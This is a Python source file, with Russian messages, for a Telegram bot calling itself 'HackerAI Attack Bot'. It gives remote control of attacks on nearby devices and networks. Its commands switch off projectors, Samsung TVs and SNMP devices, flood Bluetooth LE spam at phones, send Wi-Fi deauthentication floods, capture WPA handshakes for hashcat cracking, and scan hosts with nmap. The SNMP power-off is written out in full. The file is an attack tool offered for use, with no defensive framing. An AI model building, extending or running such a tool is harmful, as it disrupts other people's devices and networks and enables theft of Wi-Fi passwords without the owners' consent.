#!/usr/bin/env python3
"""
HackerAI Attack Bot v2.0 — Telegram Bot для управления атаками
"""
import sys
import os
import logging
import threading
from datetime import datetime

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from config import BOT_TOKEN, ADMIN_IDS, TARGETS, BLE_DEFAULT_COUNT

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

TEMPLATE_TOKEN = "ТВОЙ_ТОКЕН_ОТ_BOTFATHER"

# ===== Импорт модулей =====
MODULES = {}
ERRORS = []

try:
    from modules.ble_spam import BLEEngine
    MODULES["ble"] = BLEEngine
except Exception as e:
    ERRORS.append(f"BLE: {e}")

try:
    from modules.pjlink import power_off as pj_power_off, get_info as pj_info
    MODULES["pjlink"] = True
except Exception as e:
    ERRORS.append(f"PJLink: {e}")

try:
    from modules.samsung_tv import power_off as samsung_power_off
    MODULES["samsung"] = True
except Exception as e:
    ERRORS.append(f"Samsung: {e}")

try:
    from modules.wifi_deauth import deauth, scan_networks
    MODULES["deauth"] = True
except Exception as e:
    ERRORS.append(f"Deauth: {e}")

try:
    from modules.wifi_crack import HandshakeCapture
    MODULES["crack"] = HandshakeCapture
except Exception as e:
    ERRORS.append(f"Crack: {e}")

try:
    from modules.network_scan import nmap_scan, ping_sweep
    MODULES["scan"] = True
except Exception as e:
    ERRORS.append(f"Scan: {e}")

try:
    import telebot
except ImportError:
    print("pip install pyTelegramBotAPI")
    sys.exit(1)

bot = telebot.TeleBot(BOT_TOKEN)

# ===== Вспомогательные функции =====
def is_admin(user_id):
    return user_id in ADMIN_IDS

def get_hostname():
    try:
        import platform
        return platform.node()
    except:
        return "unknown"

# ===== Команды бота =====
@bot.message_handler(commands=["start", "help"])
def cmd_help(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "Запрещено")
        return
    text = (
        "HackerAI Attack Bot\n\n"
        "Атаки:\n"
        "/pjkill <IP> -- PJLink Power Off\n"
        "/samsung <IP> -- Samsung TV Power Off\n"
        "/snmpkill <IP> -- SNMP Power Off\n\n"
        "BLE:\n"
        "/ble <profile> [count] -- BLE Spam\n"
        "/blescan -- BLE сканирование\n"
        "/ble stop\n\n"
        "Wi-Fi:\n"
        "/deauth <BSSID> [count]\n"
        "/crack_scan -- сканировать эфир (airodump)\n"
        "/crack_start <BSSID> <ch> -- захват handshake\n"
        "/crack_stop -- остановить и получить .cap\n"
        "/crack_list -- список захваченных файлов\n"
        "/wifi_scan -- сканирование сетей\n\n"
        "Сеть:\n"
        "/nmap <IP> -- Nmap сканирование\n"
        "/ping_sweep <subnet> -- Ping sweep\n"
    )
    bot.reply_to(message, text)

@bot.message_handler(commands=["pjkill"])
def cmd_pjkill(message):
    if not is_admin(message.from_user.id):
        return
    args = message.text.split()
    if len(args) < 2:
        ip = TARGETS.get("projector")
        if not ip:
            bot.reply_to(message, "Укажи IP: /pjkill 192.168.1.100")
            return
    else:
        ip = args[1]
    if "pjlink" not in MODULES:
        bot.reply_to(message, "Модуль PJLink не загружен")
        return
    bot.reply_to(message, f"Выключаю проектор {ip}...")
    try:
        ok, msg = pj_power_off(ip)
        bot.send_message(message.chat.id, f"{'OK' if ok else 'FAIL'}: {msg}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["samsung"])
def cmd_samsung(message):
    if not is_admin(message.from_user.id):
        return
    args = message.text.split()
    if len(args) < 2:
        ip = TARGETS.get("tv")
        if not ip:
            bot.reply_to(message, "Укажи IP: /samsung 192.168.1.50")
            return
    else:
        ip = args[1]
    if "samsung" not in MODULES:
        bot.reply_to(message, "Модуль Samsung не загружен")
        return
    bot.reply_to(message, f"Выключаю Samsung {ip}...")
    try:
        ok, msg = samsung_power_off(ip)
        bot.send_message(message.chat.id, f"{'OK' if ok else 'FAIL'}: {msg}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["blescan"])
def cmd_blescan(message):
    if not is_admin(message.from_user.id):
        return
    bot.reply_to(message, "Сканирую BLE... 5 сек")
    try:
        import subprocess, time as t
        proc = subprocess.Popen(
            ["hcitool", "lescan", "--duplicates"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True
        )
        t.sleep(5)
        proc.terminate()
        output = proc.stdout.read() if proc.stdout else ""
        devices = {}
        for line in output.split('\n'):
            parts = line.strip().split(None, 1)
            if len(parts) >= 2 and ':' in parts[0]:
                mac = parts[0].upper()
                name = parts[1]
                if name != "(unknown)":
                    devices[mac] = name
        if not devices:
            bot.send_message(message.chat.id, "Устройства не найдены")
            return
        result = f"Найдено {len(devices)}:\n\n"
        for mac, name in sorted(devices.items(), key=lambda x: x[1])[:30]:
            result += f"  {name} ({mac})\n"
        bot.send_message(message.chat.id, result[:3000])
    except FileNotFoundError:
        bot.send_message(message.chat.id, "hcitool не установлен")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["ble"])
def cmd_ble(message):
    if not is_admin(message.from_user.id):
        return
    if "ble" not in MODULES:
        bot.reply_to(message, "Модуль BLE не загружен")
        return
    args = message.text.split()
    if len(args) >= 2 and args[1] == "stop":
        if hasattr(cmd_ble, "engine") and cmd_ble.engine:
            try:
                cmd_ble.engine.stop()
                cmd_ble.engine = None
                bot.reply_to(message, "BLE Spam остановлен")
            except Exception as e:
                bot.reply_to(message, f"Ошибка: {e}")
        else:
            bot.reply_to(message, "BLE Spam не запущен")
        return
    profile = args[1] if len(args) >= 2 else "all"
    count = int(args[2]) if len(args) >= 3 else BLE_DEFAULT_COUNT
    valid = ["all", "iphone", "android", "projector", "panic", "audio", "smart_home", "wearables"]
    if profile not in valid:
        bot.reply_to(message, f"Профили: {', '.join(valid)}")
        return
    bot.reply_to(message, f"BLE Spam: {profile} x{count}")
    def run_ble():
        engine = BLEEngine()
        cmd_ble.engine = engine
        try:
            sent = engine.spam(profile=profile, count=count)
            cmd_ble.engine = None
            bot.send_message(message.chat.id, f"Готово: {sent} пакетов")
        except Exception as e:
            cmd_ble.engine = None
            bot.send_message(message.chat.id, f"Ошибка: {e}")
    t = threading.Thread(target=run_ble, daemon=True)
    t.start()

cmd_ble.engine = None

@bot.message_handler(commands=["deauth"])
def cmd_deauth(message):
    if not is_admin(message.from_user.id):
        return
    if "deauth" not in MODULES:
        bot.reply_to(message, "Модуль Deauth не загружен")
        return
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Укажи BSSID: /deauth AA:BB:CC:DD:EE:FF [count]")
        return
    bssid = args[1].upper()
    count = int(args[2]) if len(args) >= 3 else 50
    bot.reply_to(message, f"Deauth: {count} на {bssid}")
    try:
        ok, msg = deauth(bssid, count)
        bot.send_message(message.chat.id, f"{'OK' if ok else 'FAIL'}: {msg}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

# ===== Handshake Capture =====
_crack_instances = {}

@bot.message_handler(commands=["crack_scan", "crack-scan"])
def cmd_crack_scan(message):
    if not is_admin(message.from_user.id):
        return
    if "crack" not in MODULES:
        bot.reply_to(message, "Модуль Crack не загружен")
        return
    bot.reply_to(message, "Сканирую Wi-Fi через airodump... 10 сек")
    try:
        hc = HandshakeCapture()
        result = hc.scan()
        bot.send_message(message.chat.id, f"Результат:\n{result[:3000]}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["crack_start", "crack-start"])
def cmd_crack_start(message):
    if not is_admin(message.from_user.id):
        return
    if "crack" not in MODULES:
        bot.reply_to(message, "Модуль Crack не загружен")
        return
    args = message.text.split()
    if len(args) < 3:
        bot.reply_to(message, "Использование: /crack_start <BSSID> <channel>")
        bot.reply_to(message, "Пример: /crack_start AA:BB:CC:DD:EE:FF 6")
        return
    bssid = args[1].upper()
    channel = args[2]
    chat_id = message.chat.id
    bot.reply_to(message, f"Захват handshake: {bssid} (канал {channel})...")
    try:
        hc = HandshakeCapture()
        _crack_instances[chat_id] = hc
        hc.start_capture(bssid, channel)
        bot.send_message(chat_id, "Захват запущен. /crack_stop чтобы остановить и получить .cap")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["crack_stop", "crack-stop"])
def cmd_crack_stop(message):
    if not is_admin(message.from_user.id):
        return
    chat_id = message.chat.id
    if chat_id not in _crack_instances:
        bot.reply_to(message, "Нет активного захвата")
        return
    try:
        hc = _crack_instances.pop(chat_id)
        hc.stop_capture()
        cap = hc.get_latest_cap()
        if cap:
            bot.send_message(chat_id, f"Захват остановлен. Файл: {cap}")
            bot.send_message(chat_id, "Скопируй на ПК и взламывай: hashcat -m 22000 файл.hc22000 wordlist.txt")
        else:
            bot.send_message(chat_id, "Захват остановлен. .cap файл не найден")
    except Exception as e:
        bot.send_message(chat_id, f"Ошибка: {e}")

@bot.message_handler(commands=["crack_list", "crack-list"])
def cmd_crack_list(message):
    if not is_admin(message.from_user.id):
        return
    if "crack" not in MODULES:
        bot.reply_to(message, "Модуль Crack не загружен")
        return
    try:
        hc = HandshakeCapture()
        files = hc.get_captures()
        if not files:
            bot.reply_to(message, "Нет захваченных файлов")
            return
        bot.send_message(message.chat.id, "Файлы:\n" + "\n".join(files))
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["wifi_scan", "wifi-scan"])
def cmd_wifi_scan(message):
    if not is_admin(message.from_user.id):
        return
    bot.reply_to(message, "Сканирую Wi-Fi...")
    try:
        result = scan_networks()
        bot.send_message(message.chat.id, f"Результат:\n{result[:3000]}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["nmap"])
def cmd_nmap(message):
    if not is_admin(message.from_user.id):
        return
    if "scan" not in MODULES:
        bot.reply_to(message, "Модуль Scan не загружен")
        return
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Укажи IP: /nmap 192.168.1.100")
        return
    target = args[1]
    bot.reply_to(message, f"Сканирую {target}...")
    try:
        result = nmap_scan(target)
        bot.send_message(message.chat.id, f"Результат:\n{result[:3000]}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["ping_sweep", "ping-sweep"])
def cmd_ping_sweep(message):
    if not is_admin(message.from_user.id):
        return
    if "scan" not in MODULES:
        bot.reply_to(message, "Модуль Scan не загружен")
        return
    args = message.text.split()
    subnet = args[1] if len(args) >= 2 else "192.168.1.0/24"
    bot.reply_to(message, f"Ищу хосты в {subnet}...")
    try:
        result = ping_sweep(subnet)
        bot.send_message(message.chat.id, f"Результат:\n{result[:2000]}")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

@bot.message_handler(commands=["snmpkill"])
def cmd_snmpkill(message):
    if not is_admin(message.from_user.id):
        return
    args = message.text.split()
    if len(args) < 2:
        bot.reply_to(message, "Укажи IP: /snmpkill 192.168.1.100")
        return
    ip = args[1]
    bot.reply_to(message, f"SNMP Kill на {ip}...")
    try:
        import subprocess
        oids = [
            "1.3.6.1.4.1.11.2.3.9.1.1.3.0",
            "1.3.6.1.4.1.171.11.113.1.2.1.1.3.0",
        ]
        results = []
        for oid in oids:
            cmd = ["snmpset", "-v1", "-c", "public", ip, oid, "i", "3"]
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
            if r.returncode == 0:
                results.append(f"OK {oid}")
            else:
                results.append(f"NO {oid}: {r.stderr[:80]}")
        bot.send_message(message.chat.id, "\n".join(results))
    except FileNotFoundError:
        bot.send_message(message.chat.id, "snmpset не установлен")
    except Exception as e:
        bot.send_message(message.chat.id, f"Ошибка: {e}")

# ===== Обработчик неизвестных команд =====
@bot.message_handler(func=lambda m: m.text and m.text.startswith('/'))
def cmd_unknown(message):
    if is_admin(message.from_user.id):
        bot.reply_to(message, "Неизвестная команда. /help")

# ===== Запуск =====
def main():
    print("HackerAI Attack Bot v2.0")
    print("---")
    if BOT_TOKEN == TEMPLATE_TOKEN or BOT_TOKEN == "":
        print("Ошибка: вставь токен в config.py!")
        sys.exit(1)
    if not ADMIN_IDS or ADMIN_IDS == [123456789]:
        print("ВНИМАНИЕ: ADMIN_IDS не настроен! Любой может управлять ботом.")
    print(f"Модули: {', '.join(MODULES.keys()) if MODULES else '(нет)'}")
    print(f"Ошибки: {len(ERRORS)}")
    for e in ERRORS:
        print(f"  ! {e}")
    print(f"Бот запущен. /help")
    try:
        bot.infinity_polling()
    except KeyboardInterrupt:
        print("Бот остановлен")

if __name__ == "__main__":
    main()
